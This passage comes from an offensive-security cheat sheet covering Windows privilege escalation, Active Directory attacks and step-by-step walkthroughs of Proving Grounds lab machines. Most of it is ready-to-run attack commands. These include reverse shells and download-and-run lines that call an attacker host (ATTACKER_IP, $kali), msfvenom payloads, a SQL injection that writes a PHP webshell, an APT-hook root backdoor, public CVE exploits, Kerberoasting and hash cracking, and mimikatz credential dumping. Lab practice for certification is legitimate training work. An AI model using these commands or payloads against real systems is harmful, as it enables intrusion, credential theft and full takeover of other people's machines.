	IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/PowerUp.ps1')

**bypass execution policy**
	powershell -ep bypass

**import and run all checks**
	Import-Module .\PowerUp.ps1
	Invoke-AllChecks

**get modifiable services**
	Get-ModifiableService

**get unquoted paths**
	Get-ServiceUnquoted

### SharpUp (GhostPack)

**download SharpUp**
	# https://github.com/GhostPack/SharpUp
	# Pre-compiled: https://github.com/r3motecontrol/Ghostpack-CompiledBinaries

**run all checks**
	.\SharpUp.exe audit

**check modifiable services**
	.\SharpUp.exe audit ModifiableServices

**check unquoted service paths**
	.\SharpUp.exe audit UnquotedServicePath

**check modifiable binaries**
	.\SharpUp.exe audit ModifiableServiceBinaries

**check AlwaysInstallElevated**
	.\SharpUp.exe audit AlwaysInstallElevated

**check token privileges**
	.\SharpUp.exe audit TokenPrivileges

**check registry autorun**
	.\SharpUp.exe audit RegistryAutoRuns

**check modifiable registry autorun**
	.\SharpUp.exe audit ModifiableRegistryAutoRuns

**check cached credentials**
	.\SharpUp.exe audit CachedGPPPassword

**download via certutil (in-engagement)**
	certutil -urlcache -f http://$kali/SharpUp.exe C:\Windows\Temp\SharpUp.exe && C:\Windows\Temp\SharpUp.exe audit

**run via evil-winrm upload**
	upload /path/to/SharpUp.exe
	.\SharpUp.exe audit

### PrivescCheck

**run PrivescCheck**
	powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"

### WinPEAS

**quiet run**
	winPEAS.exe quiet

**cmd checks**
	winPEAS.exe cmd

**systeminfo checks**
	winPEAS.exe systeminfo

### AlwaysInstallElevated

**verify registry keys**
	reg query HKCU\Software\Policies\Microsoft\Windows\Installer
	reg query HKLM\Software\Policies\Microsoft\Windows\Installer

**make MSI payload**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi > shell.msi

**run MSI silently**
	msiexec /quiet /qn /i shell.msi

### Token Impersonation (Potato)

**GodPotato whoami test**
	.\GodPotato-NET4.exe -cmd "cmd /c whoami"

**GodPotato reverse shell**
	.\GodPotato-NET4.exe -cmd "C:\Users\user\Desktop\nc.exe 4444 -e cmd.exe"

**SigmaPotato add admin**
	.\sp.exe "net localgroup administrators user /add"

### PATH Hijack

**check PATH**
	echo %PATH%
	Get-ChildItem Env:PATH

**check dir permissions**
	icacls "C:\Program Files\App"
	accesschk.exe -uwdq "C:\Program Files\App"

**generate replacement exe**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe > backup.exe

### Service / Unquoted Path

**generate service payload**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe > shell.exe

**restart vulnerable service**
	sc stop VulnService
	sc start VulnService

### DLL Hijacking

**find service paths**
	wmic service get name,displayname,pathname,startmode

**check dir perms**
	icacls "C:\Program Files\App"

## Active Directory

### AD Enumeration (CMD)

**list domain users**
	net user /domain

**list domain groups**
	net group /domain

**domain admins**
	net group "Domain Admins" /domain

**enterprise admins**
	net group "Enterprise Admins" /domain

**domain password policy**
	net accounts /domain

**locate DC**
	nltest /dsgetdc:<domain>

**get current domain**
	[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()

### PowerView Enumeration

**import PowerView**
	Import-Module .\PowerView.ps1

**load from attacker**
	. C:\AD\Tools\PowerView.ps1

**Get-NetDomain**
	Get-NetDomain

**Get-NetUser**
	Get-NetUser | select samaccountname,description

**Get-NetGroup**
	Get-NetGroup

**Get-NetComputer**
	Get-NetComputer | select dnshostname

**Get-NetSession**
	Get-NetSession

**Get-NetShare**
	Get-NetShare

**Find ACL misconfigs**
	Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "Domain Users"}

**Get-DomainTrust**
	Get-DomainTrust

**Get-ForestDomain**
	Get-ForestDomain -Verbose

**Get domain GPOs**
	Get-DomainGPO

**Get domain OUs**
	Get-DomainOU | select name

### BloodHound / SharpHound

**SharpHound collect all**
	SharpHound.exe -c All

**SharpHound from PS**
	Invoke-BloodHound -CollectionMethod All

**start BloodHound UI**
	bloodhound

**neo4j start**
	sudo neo4j start

### AS-REP Roasting

**What is AS-REP Roasting?**
	# Targets AD accounts with 'Do not require Kerberos preauthentication' set.
	# Without preauth, the KDC returns an AS-REP encrypted with the user's password hash.
	# An attacker can request this offline and crack it without ever touching a session.

**GetNPUsers (user list)**
	impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc-ip> -no-pass

**GetNPUsers (auth'd, save to file)**
	impacket-GetNPUsers -dc-ip $dc -request -outputfile hashes.asreproast corp.com/pete

**Rubeus AS-REP roast (Windows)**
	.\Rubeus.exe asreproast /nowrap

**find hashcat Kerberos mode**
	hashcat --help | grep -i 'Kerberos'

**crack AS-REP hash (mode 18200)**
	sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

### Kerberoasting

**What is Kerberoasting?**
	# Any authenticated domain user can request a TGS ticket for any SPN.
	# The TGS is encrypted with the service account's NTLM hash.
	# Extract the ticket offline and crack it — no elevated privileges required.
	# Targets: service accounts with SPNs (SQL, IIS, custom apps, etc.)

**Rubeus kerberoast (Windows, save to file)**
	.\Rubeus.exe kerberoast /outfile:hashes.kerberoast

**view captured hashes**
	cat hashes.kerberoast

**find hashcat Kerberos mode**
	hashcat --help | grep -i 'Kerberos'

**crack TGS hash (mode 13100)**
	sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

**GetUserSPNs from Linux (impacket)**
	sudo impacket-GetUserSPNs -request -dc-ip $dc corp.com/pete

**crack second kerberoast file**
	sudo hashcat -m 13100 hashes.kerberoast2 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

**Kerbrute user enum**
	kerbrute userenum --dc <dc-ip> -d domain.local userlist.txt

### Silver Tickets (Mimikatz)

**test access before silver ticket**
	iwr -UseDefaultCredentials http://web04

**dump logon passwords (get NTLM hash)**
	.\mimikatz.exe
	privilege::debug
	sekurlsa::logonpasswords

**get current user SID**
	whoami /user

**forge silver ticket + inject (HTTP service)**
	.\mimikatz.exe
	privilege::debug
	kerberos::golden /sid:S-1-5-21-XXXX /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:<NTLM_HASH> /user:jeffadmin

**verify ticket injected**
	klist

**test access after silver ticket**
	iwr -UseDefaultCredentials http://web04

### DCSync (Mimikatz)

**dcsync specific user**
	.\mimikatz.exe
	lsadump::dcsync /user:corp\dave

**dcsync Administrator**
	lsadump::dcsync /user:corp\Administrator

**crack dcsync NTLM hash**
	hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

### Lateral Movement

**evil-winrm**
	evil-winrm -i <target-ip> -u <user> -p <pass>

**impacket-psexec**
	impacket-psexec <domain>/<user>:<pass>@<target>

**impacket-wmiexec**
	impacket-wmiexec <domain>/<user>:<pass>@<target>

**crackmapexec smb exec**
	crackmapexec smb <target> -u <user> -p <pass> -x whoami

**LDAP search**
	ldapsearch -x -H ldap://<dc-ip> -b 'dc=domain,dc=local'

### Pass-the-Hash (PTH)

**evil-winrm PTH**
	evil-winrm -i <target-ip> -u <user> -H <ntlm_hash>

**psexec PTH**
	impacket-psexec -hashes :<ntlm_hash> <domain>/<user>@<target>

**xfreerdp PTH**
	xfreerdp /u:<user> /pth:<ntlm_hash> /v:<target>

**crackmapexec PTH**
	crackmapexec smb <subnet> -u <user> -H <ntlm_hash>

**wmiexec PTH**
	impacket-wmiexec -hashes :<ntlm_hash> <domain>/<user>@<target>

### Overpass-the-Hash / Tickets

**Rubeus asktgt OPTH**
	.\Rubeus.exe asktgt /user:<user> /rc4:<ntlm_hash> /ptt

**Rubeus ptt inject**
	.\Rubeus.exe ptt /ticket:<ticket.kirbi>

**Mimikatz golden ticket**
	kerberos::golden /user:Administrator /domain:<domain> /sid:<sid> /krbtgt:<hash> /ptt

**Mimikatz ptt**
	kerberos::ptt <ticket.kirbi>

**klist (verify ticket)**
	klist

### DCSync / Secretsdump

**secretsdump all hashes**
	impacket-secretsdump <domain>/<user>:<pass>@<dc-ip>

**secretsdump PTH**
	impacket-secretsdump -hashes :<ntlm_hash> <domain>/<user>@<dc-ip>

**Mimikatz DCSync**
	lsadump::dcsync /user:Administrator

**Mimikatz logon passwords**
	sekurlsa::logonpasswords

**SAM dump (registry)**
	reg save HKLM\SAM sam.bak
	reg save HKLM\SYSTEM system.bak

## PG Writeup Techniques

### Shell Stabilization (Linux)

**spawn pty with python3**
	python3 -c 'import pty;pty.spawn("/bin/bash")'

**set TERM**
	export TERM=xterm

**background shell + fix**
	# Press Ctrl+Z, then run:
	stty raw -echo; fg

**set terminal size**
	stty rows 38 columns 116

### Banner Grabbing (Mice — RemoteMouse)

**nc banner grab RemoteMouse port**
	nc $target 1978

**banner grab response payload**
	SIN 15win nop nop 300

**RemoteMouse RCE — drop nc.exe**
	python3 RemoteMouse-3.008-Exploit.py -t $target -v --cmd 'powershell -c "curl http://LHOST/nc.exe -o C:/Windows/Temp/nc.exe"'

**RemoteMouse RCE — reverse shell**
	python3 RemoteMouse-3.008-Exploit.py -t $target -v --cmd 'powershell -c "C:/Windows/Temp/nc.exe LHOST 443 -e cmd"'

**nc.exe repo (int0x33)**
	# https://github.com/int0x33/nc.exe

### PostgreSQL RCE (Nibbles)

**connect with default creds**
	psql -h $target -p 5437 -U postgres

**default password**
	postgres

**chmod exploit script**
	sudo chmod +x postgresql_rce.py

**PostgreSQL RCE (squid22 repo)**
	# https://github.com/squid22/PostgreSQL_RCE
	python3 postgresql_rce.py

**listener for PostgreSQL shell**
	nc -lnvp 80

**SUID find after shell**
	find / -perm -4000 -type f 2>/dev/null

**default creds list (netbiosX)**
	# https://github.com/netbiosX/Default-Credentials/blob/master/PostgreSQL-Default-Password-List.md

### SimplePHPGal RCE + MySQL (Snookums)

**anonymous FTP login**
	ftp $target
	# user: anonymous
	# pass: anonymous

**SimplePHPGal RCE exploit**
	# https://github.com/beauknowstech/SimplePHPGal-RCE.py
	python3 SimplePHPGal-RCE.py -t http://$target -l LHOST -p 33060

**MySQL login with found creds**
	mysql -u root -p

**show databases**
	show databases;

**use database**
	use SimplePHPGal;

**dump users table**
	select * from users;

**base64 double decode hash**
	echo 'BASE64HASH' | base64 -d | base64 -d

**su with cracked password**
	su michael

**check /var/www/html for creds**
	ls -la /var/www/html
	cat /var/www/html/db.php

### Medjed (PG) — Ruby on Rails SQLi → PHP Webshell → BarracudaDrive PrivEsc

**Step 1: Full port scan**
	sudo nmap -p- $target

**Step 2: Targeted service scan on key ports**
	sudo nmap -p 135,139,445,3306,30021,33033,44330,45332,45443 -sC -sV $target

**Step 3: gobuster on port 45332 (PHP/Apache)**
	gobuster dir -u http://$target:45332 -w /usr/share/wordlists/dirb/common.txt

**Step 4: Get DOCUMENT\_ROOT from phpinfo**
	curl http://$target:45332/phpinfo.php | grep 'DOCUMENT_ROOT' | html2text
	# Result: C:/xampp/htdocs

**Step 5: FTP anonymous login (port 30021)**
	ftp $target 30021
	# user: anonymous | pass: anonymous
	# Lists Ruby on Rails app source files

**Step 6: Password reset via reminder hint (port 33033)**
	# Navigate to: http://$target:33033/users/reminder
	# Username: jerren.devops
	# Reminder: paranoid   (keyword from user motto 'Only the paranoid survive')
	# New Password: password123

**Step 7: Login to Rails app**
	# http://$target:33033
	# jerren.devops:password123

**Step 8: Navigate to SQLi endpoint**
	# http://$target:33033/slug
	# Submit: ' (single quote) → SQL error confirms injection

**Step 9: SQLi UNION → write PHP webshell to XAMPP web root**
	' UNION SELECT ("<?php echo passthru($_GET['cmd']);") INTO OUTFILE 'C:/xampp/htdocs/cmd.php' -- -'

**Step 10: Test RCE via webshell on port 45332**
	curl http://$target:45332/cmd.php?cmd=whoami

**Step 11: Generate reverse shell payload**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=$kali LPORT=4444 -f exe -o shell.exe

**Step 12: Host payload**
	python3 -m http.server 80

**Step 13: Download payload via webshell (certutil)**
	curl "http://$target:45332/cmd.php?cmd=certutil+-urlcache+-f+http://$kali/shell.exe+C:\\Windows\\Temp\\shell.exe"

**Step 14: Start listener**
	nc -lvnp 4444

**Step 15: Execute payload via webshell**
	curl "http://$target:45332/cmd.php?cmd=C:\\Windows\\Temp\\shell.exe"

**Step 16: BarracudaDrive PrivEsc — check insecure folder perms**
	icacls "C:\Program Files\BarracudaDrive"
	# Look for: Everyone:(OI)(CI)(F) or BUILTIN\Users write perms

**Step 17: Replace BarracudaDrive service binary or DLL**
	# Copy shell.exe to the writable BarracudaDrive directory
	copy C:\Windows\Temp\shell.exe "C:\Program Files\BarracudaDrive\<vuln_binary>.exe"

**Step 18: Restart BarracudaDrive service (runs as SYSTEM)**
	sc stop BarracudaDrive && sc start BarracudaDrive
	# Catch SYSTEM shell on listener

**Step 19: Grab proof**
	type C:\Users\Administrator\Desktop\proof.txt

### Flimsy (PG) — Apache APISIX CVE-2022-24112 RCE → APT Cronjob PrivEsc

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Port 43500: OpenResty web app (Apache APISIX)

**Step 2: Nikto scan to fingerprint APISIX version**
	nikto -h http://$target:43500
	# Find: APISIX/2.8 → vulnerable to CVE-2022-24112

**Step 3: Clone APISIX CVE-2022-24112 exploit**
	git clone https://github.com/twseptian/cve-2022-24112
	cd cve-2022-24112

**Step 4: Start nc listener**
	nc -lvnp 80

**Step 5: Run APISIX RCE exploit**
	python3 exploit.py -u http://$target:43500 -c 'bash -i >& /dev/tcp/$kali/80 0>&1'
	# Catch reverse shell as low-priv user

**Step 6: Stabilize TTY**
	python3 -c 'import pty;pty.spawn("/bin/bash")'

**Step 7: Transfer + run LinPEAS**
	wget http://$kali/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh
	# Find: cronjob running apt-get update as root

**Step 8: Confirm /etc/apt/apt.conf.d is writable**
	ls -la /etc/apt/apt.conf.d

**Step 9: Start second nc listener for root shell**
	nc -lvnp 4444

**Step 10: Inject APT hook reverse shell**
	echo 'APT::Update::Pre-Invoke {"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $kali 4444 >/tmp/f"};' > /etc/apt/apt.conf.d/pwn
	# Wait for cron to trigger apt-get update → root shell

**Step 11: Grab proof**
	cat /root/proof.txt

### ClamAV (PG) — Sendmail clamav-milter RCE → Root Bind Shell

**Step 1: Full nmap scan**
	sudo nmap -p- $target

**Step 2: Aggressive scan on open ports**
	sudo nmap -A -p 25,80,110,143,443 $target
	# Identify: ESMTP Sendmail + clamav-milter

**Step 3: SNMP enumeration to confirm clamav-milter**
	snmp-check $target -c public
	# Find: clamav-milter running in black-hole-mode

**Step 4: Find exploit (EDB-4761)**
	searchsploit clamav milter
	# https://www.exploit-db.com/exploits/4761

**Step 5: Mirror exploit**
	searchsploit -m 4761

**Step 6: Run exploit (creates bind shell on port 31337)**
	chmod +x 4761.pl
	perl 4761.pl $target
	# Exploit opens bind shell as root on port 31337

**Step 7: Connect to root bind shell**
	nc $target 31337
	id
	# uid=0(root)

**Step 8: Grab proof**
	cat /root/proof.txt

### Pelican (PG) — Exhibitor UI Command Injection → gcore Password Dump → root

**Step 1: Full nmap scan**
	sudo nmap -p- $target

**Step 2: Aggressive scan**
	sudo nmap -A -p 2181,8080,8081 $target
	# Port 2181: Apache Zookeeper | Port 8080: Exhibitor UI

**Step 3: Browse Exhibitor UI**
	# Navigate to: http://$target:8080/exhibitor/v1/ui/index.html
	# Note serverId and serverSpec values from Config tab

**Step 4: Create data.json RCE payload**
	# Set javaEnvironment field to:
	"javaEnvironment": "export FOO=bar;bash -i >& /dev/tcp/$kali/8080 0>&1"

**Step 5: Start nc listener**
	nc -lvnp 8080

**Step 6: Trigger RCE via Exhibitor curl**
	curl -s -X POST -H 'Content-Type: application/json' http://$target:8080/exhibitor/v1/config/set -d @data.json
	# Catch shell as charles

**Step 7: Check sudo privileges**
	sudo -l
	# Find: (root) NOPASSWD: /usr/bin/gcore

**Step 8: Find password-store process**
	ps auxwww | grep password
	# Note PID of /usr/bin/password-store running as root

**Step 9: Dump process memory with gcore**
	sudo /usr/bin/gcore <PID>
	# Creates core.<PID> file

**Step 10: Extract root password from core dump**
	strings core.<PID> | grep -i passw
	# Find cleartext root credentials

**Step 11: Switch to root**
	su root
	# Enter found password

**Step 12: Grab proof**
	cat /root/proof.txt

### FunBoxEasy (PG) — SQLi/Default Creds → File Upload RCE → sudo pkexec/time PrivEsc

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target

**Step 2: Gobuster directory enum**
	gobuster dir -u http://$target -w /usr/share/wordlists/dirb/common.txt -t 30
	# Find: /store, /admin, /secret

**Step 3: Try default creds on store admin**
	# Navigate to: http://$target/store/admin.php
	# Try: admin:admin → success

**Step 4: SQLi test on book page**
	curl "http://$target/store/book.php?bookisbn=' or 1=1; --"
	# SQL error = injectable

**Step 5: SQLMap dump credentials**
	sqlmap -u "http://$target/store/book.php?bookisbn=1" -D store --tables --dump --batch
	# Result: admin:admin

**Step 6: Upload PHP reverse shell via Add New Book**
	# Download pentestmonkey reverse shell
	# Edit LHOST/LPORT, upload as shell.php via http://$target/store/admin_add.php
	# Set Publisher to 'Apress'

**Step 7: Start listener + trigger shell**
	nc -lvnp 4444
	# Browse to: http://$target/store/ to trigger shell as www-data

**Step 8: Find password.txt in /home/tony**
	cat /home/tony/password.txt
	# Find SSH password

**Step 9: SSH as tony**
	ssh tony@$target
	# Use found password

**Step 10: Check sudo permissions**
	sudo -l
	# Find: /usr/bin/pkexec, /usr/bin/time, /usr/bin/mtr

**Step 11: PrivEsc via pkexec**
	sudo /usr/bin/pkexec /bin/bash
	# Get root shell

**Step 11 (alt): PrivEsc via time**
	sudo /usr/bin/time /bin/bash
	# Get root shell

**Step 12: Grab proof**
	cat /root/proof.txt

### Pebbles (PG) — ZoneMinder SQLi → sqlmap OS Shell → Root

**Step 1: Full nmap scan**
	sudo nmap -p- $target
	# Find port 3305 (non-standard HTTP)

**Step 2: dirb on port 3305**
	dirb http://$target:3305 /usr/share/wordlists/dirb/big.txt
	# Find: /zm/ (ZoneMinder)

**Step 3: Fingerprint ZoneMinder version**
	# Browse: http://$target:3305/zm/
	# Check version → vulnerable to SQLi (EDB-41239)

**Step 4: Capture POST via Burp + test SQLi (time-based)**
	# Click Add New Monitor → Save
	# Intercept POST → Repeater
	# Body: view=monitor&action=save&mid=0&limit=1;sleep(5)--
	# 5-second delay = confirmed SQLi

**Step 5: Save request to post.txt and run sqlmap OS shell**
	sqlmap -r post.txt --dbms=mysql --os-shell --batch
	# sqlmap creates UDF + drops OS shell as root

**Step 6: Get reverse shell via sqlmap OS shell**
	nc -lvnp 3305
	# In sqlmap OS shell:
	wget http://$kali/nc -O /tmp/nc && chmod +x /tmp/nc
	/tmp/nc $kali 3305 -e /bin/bash

**Step 7: Grab proof (already root)**
	cat /root/proof.txt

### Sybaris (PG) — FTP Anon + Redis MODULE LOAD RCE → Cron LD\_LIBRARY\_PATH .so Hijack (root)

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Open: 21 (FTP anon), 6379 (Redis), 3000 (HTTP)

**Step 2: Test FTP anonymous login**
	ftp $target
	# user: anonymous | pass: anonymous
	# /pub directory available — writable

**Step 3: Check Redis (empty DB)**
	telnet $target 6379
	DBSIZE
	# Returns 0 — empty

**Step 4: Clone RedisModules-ExecuteCommand**
	git clone https://github.com/n0b0dyCN/RedisModules-ExecuteCommand
	cd RedisModules-ExecuteCommand && make
	# Produces: module.so

**Step 5: Upload module.so via FTP**
	ftp $target
	passive
	cd pub
	put module.so
	bye

**Step 6: Load module into Redis via telnet**
	telnet $target 6379
	MODULE LOAD /var/ftp/pub/module.so

**Step 7: Test RCE via loaded module**
	system.exec "id"
	# uid=999(pablo)

**Step 8: Start nc listener + get reverse shell**
	nc -lvnp 4444
	# In Redis telnet:
	system.rev $kali 4444
	# Catch shell as pablo

**Step 9: Check crontab for LD\_LIBRARY\_PATH**
	cat /etc/crontab
	# Find: root cron running /usr/bin/log-sweeper with LD_LIBRARY_PATH=/usr/local/lib/utils:/usr/local/lib/dev

**Step 10: Find missing .so in log-sweeper**
	ldd /usr/bin/log-sweeper
	# Find: utils.so => not found

**Step 11: Confirm /usr/local/lib/dev is writable**
	ls -la /usr/local/lib/dev
	# Should be world-writable

**Step 12: Generate malicious utils.so**
	msfvenom -p linux/x64/shell_reverse_tcp -f elf-so -o utils.so LHOST=$kali LPORT=5555

**Step 13: Upload utils.so via FTP + deploy**
	ftp $target
	passive
	cd pub
	put utils.so
	bye
	# Then on target:
	cp /var/ftp/pub/utils.so /usr/local/lib/dev/utils.so

**Step 14: Start listener + wait for cron**
	nc -lvnp 5555
	# Cron fires within 1 min → root shell

**Step 15: Grab proof**
	cat /root/proof.txt

### Payday (PG) — CS-Cart LFI → SSH Brute Force → sudo su (root)

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Open: 22 (SSH), 80 (CS-Cart web app)

**Step 2: Fingerprint CS-Cart version via install.php**
	curl http://$target/install.php
	# Find version: 1.3.6 → vulnerable to LFI

**Step 3: searchsploit CS-Cart LFI**
	searchsploit 'CS-Cart'
	# EDB-1872: CS-Cart 1.3.x LFI via classes_dir parameter

**Step 4: LFI to read /etc/passwd (base64)**
	curl "http://$target/index.php?classes_dir=php://filter/convert.base64-encode/resource=/etc/passwd" | base64 -d
	# Find username: patrick

**Step 5: Try username as password (SSH)**
	ssh patrick@$target
	# Try password: patrick → may work

**Step 5 (alt): Hydra SSH brute force**
	hydra -l patrick -P /usr/share/wordlists/rockyou.txt ssh://$target

**Step 5 (alt2): Medusa SSH brute force**
	medusa -h $target -u patrick -P /usr/share/wordlists/rockyou.txt -M ssh

**Step 6: Check sudo permissions**
	sudo -l
	# Find: (ALL) ALL → can run everything

**Step 7: Escalate to root via sudo su**
	sudo su
	# Instant root

**Step 8: Grab proof**
	cat /root/proof.txt

### Fired (PG) — Openfire CVE-2023-32315 Auth Bypass → Plugin RCE → Embedded DB SMTP Creds → root SSH

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Open: 22 (SSH), 9090 (Openfire HTTP), 9091 (Openfire HTTPS)

**Step 2: Identify Openfire version**
	# Browse: http://$target:9090
	# Find: Openfire 4.7.3 Admin Console

**Step 3: Clone CVE-2023-32315 exploit**
	git clone https://github.com/miko550/CVE-2023-32315
	cd CVE-2023-32315
	pip3 install -r requirements.txt

**Step 4: Run exploit to create admin user**
	python3 exploit.py -t http://$target:9090
	# Output shows generated username:password

**Step 5: Login + upload management plugin JAR**
	# Login to http://$target:9090 with generated creds
	# Plugins tab → Upload Plugin → openfire-management-tool-plugin.jar
	# (from cloned repo)

**Step 6: Access management tool + RCE**
	# Server → Server Settings → Management Tool
	# Login: 123
	# Dropdown: system command
	# Command: id → confirm RCE as openfire

**Step 7: Metasploit alternative**
	msfconsole
	use exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315
	set RHOSTS $target
	run

**Step 8: Enumerate Openfire embedded-db directory**
	find /usr/share/openfire -name '*.log' 2>/dev/null
	# Find: /var/lib/openfire/embedded-db/*.log

**Step 9: Grep SMTP cleartext creds from DB log**
	grep -i smtp /var/lib/openfire/embedded-db/*.log
	# Find cleartext password: OpenFireAtEveryone (for root)

**Step 10: SSH as root with found password**
	ssh root@$target
	# Password: OpenFireAtEveryone

**Step 11: Grab proof**
	cat /root/proof.txt

### Astronaut (PG) — Grav CMS CVE-2021-21425 RCE → PHP7.4 SUID (root)

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Port 80: Grav CMS (grav-admin/)

**Step 2: Browse Grav admin login**
	# http://$target/grav-admin/admin
	# Try default creds: admin:admin → login success

**Step 3: Download CVE-2021-21425 exploit**
	wget https://github.com/CsEnox/CVE-2021-21425/raw/main/exploit.py

**Step 4: Test RCE — ping back to Kali**
	sudo tcpdump -i tun0 icmp &
	python3 exploit.py -t http://$target -c 'ping -c 3 $kali'
	# Confirm ICMP packets received

**Step 5: Start nc listener**
	nc -lvnp 4444

**Step 6: Execute reverse shell via exploit**
	python3 exploit.py -t http://$target -c 'bash -c "bash -i >& /dev/tcp/$kali/4444 0>&1"'
	# Shell as www-data

**Step 7: Find PHP SUID binary**
	find / -perm -4000 -type f 2>/dev/null
	# Find: /usr/bin/php7.4

**Step 8: PrivEsc via PHP SUID (GTFOBins)**
	/usr/bin/php7.4 -r "pcntl_exec('/bin/bash', ['-p']);"
	# Get root shell

**Step 9: Grab proof**
	cat /root/proof.txt

### RubyDome (PG) — PDFKit CVE-2022-25765 RCE → sudo ruby app.rb (root)

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Open: 22 (SSH), 3000 (WEBrick Ruby — RubyDome HTML to PDF)

**Step 2: Fingerprint PDFKit via error**
	# Browse: http://$target:3000
	# Intercept POST in Burp → change url= to invalid value
	# 500 error reveals: PDFKit::ImproperWkhtmltopdfExitStatus → using PDFKit gem

**Step 3: Find CVE-2022-25765 exploit**
	searchsploit pdfkit
	# EDB-51293: PDFKit 0.8.7.2 RCE via command injection in URL parameter

**Step 4: Download exploit**
	searchsploit -m 51293

**Step 5: Start nc listener**
	nc -lvnp 1234

**Step 6: Run PDFKit RCE exploit**
	python3 51293.py -w http://$target:3000/pdf -p url -c 'ncat -e /bin/bash $kali 1234'
	# Shell as andrew

**Step 7: Check sudo permissions**
	sudo -l
	# Find: (ALL) NOPASSWD: /usr/bin/ruby /home/andrew/app/app.rb

**Step 8: Inject payload into app.rb + run as root**
	echo 'exec "/bin/bash"' > /home/andrew/app/app.rb
	sudo /usr/bin/ruby /home/andrew/app/app.rb
	# Root shell

**Step 9: Grab proof**
	cat /root/proof.txt

### Access (PG) — .htaccess Upload Bypass → Webshell → Kerberoast → SeManageVolumePrivilege (SYSTEM)

**Step 1: Nmap scan**
	sudo nmap -sC -sV $target
	# Open: 80 (HTTP) — Event/ticketing web app

**Step 2: Gobuster to find upload directory**
	gobuster dir -u http://$target -w /usr/share/wordlists/dirb/common.txt -t 30
	# Find: /uploads

**Step 3: Create .htaccess to allow .evil extension**
	echo 'AddType application/x-httpd-php .evil' > .htaccess
	# Upload via 'Buy Tickets' → Upload Image form

**Step 4: Rename wwwolf webshell and upload**
	cp wwwolf-webshell.php webshell.evil
	# Upload webshell.evil via same Upload Image form

**Step 5: Access webshell**
	curl http://$target/uploads/webshell.evil
	# Or browse to: http://$target/uploads/webshell.evil

**Step 6: Upload nc.exe via webshell**
	# Use webshell to run:
	powershell -c "curl http://$kali/nc.exe -o C:\\Windows\\Temp\\nc.exe"

**Step 7: Start nc listener**
	nc -lvnp 4444

**Step 8: Execute nc.exe reverse shell via webshell**
	C:\Windows\Temp\nc.exe $kali 4444 -e cmd.exe

**Step 9: Upgrade to PowerShell**
	powershell

**Step 10: Enumerate users (find svc\_mssql)**
	net user
	# Find: svc_mssql

**Step 11: Upload + run PowerView — find SPN on svc\_mssql**
	# Upload PowerView.ps1 via webshell
	. .\PowerView.ps1
	Get-NetUser svc_mssql | select serviceprincipalname
	# Confirms SPN → Kerberoastable

**Step 12: Upload Rubeus + Kerberoast svc\_mssql**
	# Upload Rubeus.exe via webshell
	# https://github.com/r3motecontrol/Ghostpack-CompiledBinaries
	.\Rubeus.exe kerberoast /user:svc_mssql /nowrap

**Step 13: Crack TGS hash (john)**
	john svc_mssql_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
	# Result: trustno1 (svc_mssql)

**Step 13 (alt): hashcat crack TGS**
	hashcat -m 13100 svc_mssql_hash.txt /usr/share/wordlists/rockyou.txt

**Step 14: Upload Invoke-RunasCs.ps1**
	# https://github.com/antonioCoco/RunasCs
	# Upload Invoke-RunasCs.ps1 via webshell

**Step 15: Test RunasCs as svc\_mssql**
	Import-Module .\Invoke-RunasCs.ps1
	Invoke-RunasCs -Username svc_mssql -Password trustno1 -Command whoami

**Step 16: Reverse shell as svc\_mssql via RunasCs**
	nc -lvnp 5555
	# Then in webshell:
	Invoke-RunasCs -Username svc_mssql -Password trustno1 -Command "C:\Windows\Temp\nc.exe $kali 5555 -e cmd.exe"

**Step 17: Check SeManageVolumePrivilege**
	whoami /priv
	# Look for: SeManageVolumePrivilege = Enabled

**Step 18: Upload + run SeManageVolumeExploit.exe**
	# https://github.com/CsEnox/SeManageVolumeExploit/releases
	.\SeManageVolumeExploit.exe
	# Grants Builtin\Users full perms on C:\Windows

**Step 19: Verify Windows folder permissions**
	icacls C:\Windows
	# Look for: BUILTIN\Users:(OI)(CI)(F)

**Step 20: Setup WerTrigger for SYSTEM shell**
	# https://github.com/sailay1996/WerTrigger
	# Upload: phoneinfo.dll → C:\Windows\System32\
	# Upload: Report.wer + WerTrigger.exe → same dir
	copy phoneinfo.dll C:\Windows\System32\phoneinfo.dll

**Step 21: Run WerTrigger → get SYSTEM shell**
	cd C:\Windows\Temp\
	.\WerTrigger.exe
	# No output — type commands directly (runs as SYSTEM)

**Step 22: Grab proof**
	type C:\Users\Administrator\Desktop\proof.txt

### Vault (PG) — SMB URI File Attack → NTLMv2 Capture → GPO Abuse (SYSTEM)

**Step 1: Nmap scan (AD DC fingerprint)**
	sudo nmap -sC -sV $target
	# Open: 53,88,135,139,389,445,464,593,636,3268,3389
	# Domain: vault.offsec | DC.vault.offsec

**Step 2: List SMB shares (null session)**
	smbclient -N -L //$target
	# Look for non-default share: DocumentsShare

**Step 3: Connect + test write access**
	smbclient -N //$target/DocumentsShare
	smb: \> put test.txt
	# Success = writable share

